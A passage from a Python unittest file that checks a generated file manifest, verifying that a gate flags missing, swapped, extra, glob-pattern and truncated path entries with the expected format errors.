        text = generate.render_manifest(generate.header_lines('26.13.1'), [(p, hashlib.sha256(p.encode()).hexdigest(), len(p), '644') for p in generate.EXPECTED_PATHS])
        self.assertEqual(generate.manifest_problems(text), [])
        entries, problems = gate.parse_manifest(text)
        self.assertEqual(problems, [])
        self.assertEqual(len(entries), 38)

    @neg('RG-FORMAT')
    def test_the_manifest_lists_exactly_the_38_paths(self):
        good = reg_files()
        self.assertEqual(reg(good).findings, [])
        manifest_path = gate.APP + '/GENERATOR.manifest'
        lines = good[manifest_path].split('\n')
        entry = lambda path: '%s\t%d\t644\t%s' % (sha('x'), 1, path)
        body = [l for l in lines if '\t' in l]
        head = [l for l in lines if l and '\t' not in l]

        def render(entries):
            return '\n'.join(head + sorted(entries, key=lambda l: l.split('\t')[3].encode())) + '\n'

        rep = None
        cases = {
            'a path missing': render(body[1:]),
            'a path swapped for another': render(body[1:] + [entry('src/lib/other.ts')]),
            'a hand-added path': render(body + [entry('src/lib/extra.ts')]),
            'a glob line': render(body + [entry('src/**/*.ts')]),
            'only the header (no entries)': '\n'.join(head) + '\n',
            'half of the paths': render(body[:19]),
        }
        for label, text in cases.items():
            files = dict(good)
            files[manifest_path] = text
            rep = reg(files)
            self.assertIn('RG-FORMAT', rep.ids(), label)
        files = dict(good)
        files[manifest_path] = render(body + [entry('src/lib/extra.ts')])
        self.assertTrue(any('does not write' in m for _, _, m in reg(files).findings))
        files[manifest_path] = render(body[1:])
        self.assertTrue(any('lacks a generated path' in m for _, _, m in reg(files).findings))
        return rep


if __name__ == '__main__':
    unittest.main()
